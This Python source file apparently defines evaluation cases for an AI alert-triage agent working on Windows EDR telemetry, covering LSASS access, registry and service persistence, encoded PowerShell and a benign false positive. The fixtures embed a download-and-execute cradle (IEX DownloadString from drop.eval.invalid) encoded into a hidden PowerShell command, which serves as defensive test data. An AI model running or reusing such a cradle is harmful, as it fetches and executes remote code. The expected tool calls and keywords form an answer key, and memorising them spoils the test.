"""Phase 4 扩展的 Windows EDR 评测用例集（含 LSASS、持久化、编码解码与良性误报）。"""

from __future__ import annotations

import base64

from rove.evals.cases import EvalCase, EvalFixtureData, MockTurn
from rove.llm.base import ToolCall

_ENC_PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://drop.eval.invalid/stage1.ps1')"
_ENC_B64 = base64.b64encode(_ENC_PAYLOAD.encode("utf-16le")).decode("ascii")

WINDOWS_EDR_CASES: tuple[EvalCase, ...] = (
    EvalCase(
        case_id="eval_lsass_credential_access",
        title="LSASS 凭据访问（Sysmon 10）研判",
        category="triage",
        description="非签名工具以 0x1010 访问 lsass.exe，要求识别高危凭据窃取风险。",
        alert_id="eval_alert_lsass_001",
        playbook="credential_access",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 10,
                    "EventRecordID": 501,
                    "Computer": "WIN-EDR-10",
                    "UtcTime": "2026-12-22T08:10:00Z",
                    "SourceImage": r"C:\Temp\procdump_fake.exe",
                    "SourceProcessGuid": "{cccc3333-3333-3333-3333-333333333301}",
                    "TargetImage": r"C:\Windows\System32\lsass.exe",
                    "GrantedAccess": "0x1010",
                }
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_lsass_001",
                    "ts": "2026-12-22T08:10:00Z",
                    "host": "WIN-EDR-10",
                    "rule_id": "sigma-lsass-001",
                    "rule_title": "Suspicious LSASS Memory Access",
                    "severity": "critical",
                    "process_guid": "{cccc3333-3333-3333-3333-333333333301}",
                    "image": r"C:\Temp\procdump_fake.exe",
                }
            ],
        ),
        expected_tools=["get_process_tree", "query_events"],
        required_keywords=["lsass", "0x1010", "凭据|转储|credential"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="l1", name="get_process_tree", raw_arguments='{"process_guid":"{cccc3333-3333-3333-3333-333333333301}"}')]),
            MockTurn(tool_calls=[ToolCall(id="l2", name="query_events", raw_arguments='{"target_image_contains":"lsass.exe"}')]),
            MockTurn(content="高危可疑：C:\\Temp\\procdump_fake.exe 以 0x1010 访问 lsass.exe，疑似凭据转储行为。"),
        ],
    ),
    EvalCase(
        case_id="eval_registry_run_persistence",
        title="注册表 Run 键持久化（Sysmon 13）研判",
        category="triage",
        description="检测可疑程序写入 CurrentVersion\\Run 自启动项。",
        alert_id="eval_alert_reg_001",
        playbook="persistence",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 13,
                    "EventRecordID": 502,
                    "Computer": "WIN-EDR-11",
                    "UtcTime": "2026-12-22T08:20:00Z",
                    "Image": r"C:\Users\Public\dropper.exe",
                    "ProcessGuid": "{dddd4444-4444-4444-4444-444444444401}",
                    "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SyncHost",
                    "Details": r"C:\Users\Public\persist.exe",
                }
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_reg_001",
                    "ts": "2026-12-22T08:20:00Z",
                    "host": "WIN-EDR-11",
                    "rule_id": "sigma-reg-run-001",
                    "rule_title": "Registry Run Key Persistence",
                    "severity": "high",
                    "process_guid": "{dddd4444-4444-4444-4444-444444444401}",
                }
            ],
        ),
        expected_tools=["get_process_tree", "query_events"],
        required_keywords=["Run", "持久化|自启动"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="r1", name="get_process_tree", raw_arguments='{"process_guid":"{dddd4444-4444-4444-4444-444444444401}"}')]),
            MockTurn(tool_calls=[ToolCall(id="r2", name="query_events", raw_arguments='{"target_object_contains":"CurrentVersion\\\\Run"}')]),
            MockTurn(content="检测到可疑注册表 Run 键自启动持久化项 SyncHost，指向 C:\\Users\\Public\\persist.exe。"),
        ],
    ),
    EvalCase(
        case_id="eval_encoded_powershell_decode",
        title="混淆 Base64 PowerShell 静态解码研判",
        category="triage",
        description="使用 decode_command 静态解码 UTF-16LE Base64 命令并提取恶意下载 URL。",
        alert_id="eval_alert_enc_001",
        playbook="encoded_powershell",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 1,
                    "EventRecordID": 503,
                    "Computer": "WIN-EDR-12",
                    "UtcTime": "2026-12-22T08:30:00Z",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "CommandLine": f"powershell.exe -nop -w hidden -enc {_ENC_B64}",
                    "ProcessGuid": "{eeee5555-5555-5555-5555-555555555501}",
                }
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_enc_001",
                    "ts": "2026-12-22T08:30:00Z",
                    "host": "WIN-EDR-12",
                    "rule_id": "sigma-ps-enc-001",
                    "rule_title": "Encoded PowerShell Download Cradle",
                    "severity": "high",
                    "process_guid": "{eeee5555-5555-5555-5555-555555555501}",
                    "command_line": f"powershell.exe -nop -w hidden -enc {_ENC_B64}",
                }
            ],
            iocs=[
                {
                    "indicator": "drop.eval.invalid",
                    "ioc_type": "domain",
                    "threat_label": "synthetic-dropper",
                    "confidence": "high",
                    "source": "eval-offline-feed",
                }
            ],
        ),
        expected_tools=["decode_command", "lookup_ioc"],
        required_keywords=["drop.eval.invalid", "downloadstring|下载"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="d1", name="decode_command", raw_arguments=f'{{"command":"powershell.exe -nop -w hidden -enc {_ENC_B64}"}}')]),
            MockTurn(tool_calls=[ToolCall(id="d2", name="lookup_ioc", raw_arguments='{"indicator":"drop.eval.invalid","ioc_type":"domain"}')]),
            MockTurn(content="高危可疑：静态解码发现 DownloadString 指向离线 IOC 命中域名 drop.eval.invalid。"),
        ],
    ),
    EvalCase(
        case_id="eval_service_task_persistence",
        title="服务安装与计划任务持久化（7045/4698）",
        category="triage",
        description="串联 Windows System 7045 服务安装与 Security 4698 计划任务持久化事件。",
        alert_id="eval_alert_svc_001",
        playbook="persistence",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 7045,
                    "EventRecordID": 504,
                    "Computer": "WIN-EDR-13",
                    "SystemTime": "2026-12-22T08:40:00Z",
                    "ServiceName": "FakeUpdateSvc",
                    "ImagePath": r"cmd.exe /c C:\Temp\svc.exe",
                },
                {
                    "EventID": 4698,
                    "EventRecordID": 505,
                    "Computer": "WIN-EDR-13",
                    "SystemTime": "2026-12-22T08:41:00Z",
                    "TaskName": r"\FakeUpdateTask",
                },
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_svc_001",
                    "ts": "2026-12-22T08:40:00Z",
                    "host": "WIN-EDR-13",
                    "rule_id": "sigma-svc-001",
                    "rule_title": "Suspicious Service and Scheduled Task",
                    "severity": "high",
                }
            ],
        ),
        expected_tools=["query_events"],
        required_keywords=["FakeUpdateSvc", "FakeUpdateTask", "持久化"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="v1", name="query_events", raw_arguments='{"service_name_contains":"FakeUpdate"}')]),
            MockTurn(tool_calls=[ToolCall(id="v2", name="query_events", raw_arguments='{"task_name_contains":"FakeUpdate"}')]),
            MockTurn(content="发现双重持久化行为：安装服务 FakeUpdateSvc 并创建计划任务 FakeUpdateTask。"),
        ],
    ),
    EvalCase(
        case_id="eval_benign_admin_false_positive",
        title="良性运维 PowerShell 备份脚本误报识别",
        category="false_positive",
        description="签名合法、由任务计划执行的固定备份脚本且无外连/IOC 命中，应倾向识别为误报。",
        alert_id="eval_alert_fp_001",
        playbook="alert_triage",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 1,
                    "EventRecordID": 506,
                    "Computer": "WIN-OPS-01",
                    "UtcTime": "2026-12-22T02:00:00Z",
                    "User": r"CORP\svc_backup",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "CommandLine": r"powershell.exe -File C:\Scripts\nightly_backup.ps1",
                    "ProcessGuid": "{ffff6666-6666-6666-6666-666666666601}",
                    "ParentImage": r"C:\Windows\System32\svchost.exe",
                    "Signed": "true",
                    "Signature": "Corp IT Code Signing",
                }
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_fp_001",
                    "ts": "2026-12-22T02:00:00Z",
                    "host": "WIN-OPS-01",
                    "rule_id": "sigma-ps-generic-001",
                    "rule_title": "PowerShell Script Execution",
                    "severity": "medium",
                    "process_guid": "{ffff6666-6666-6666-6666-666666666601}",
                    "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "command_line": r"powershell.exe -File C:\Scripts\nightly_backup.ps1",
                }
            ],
        ),
        expected_tools=["get_process_tree", "query_events"],
        required_keywords=["误报|良性|正常运维", "nightly_backup.ps1"],
        forbidden_keywords=["确认恶意入侵"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="f1", name="get_process_tree", raw_arguments='{"process_guid":"{ffff6666-6666-6666-6666-666666666601}"}')]),
            MockTurn(tool_calls=[ToolCall(id="f2", name="query_events", raw_arguments='{"host":"WIN-OPS-01"}')]),
            MockTurn(content="倾向误报（良性运维）：CORP\\svc_backup 执行已签名的 nightly_backup.ps1，无外连或异常行为，建议人工核对变更单。"),
        ],
    ),
)
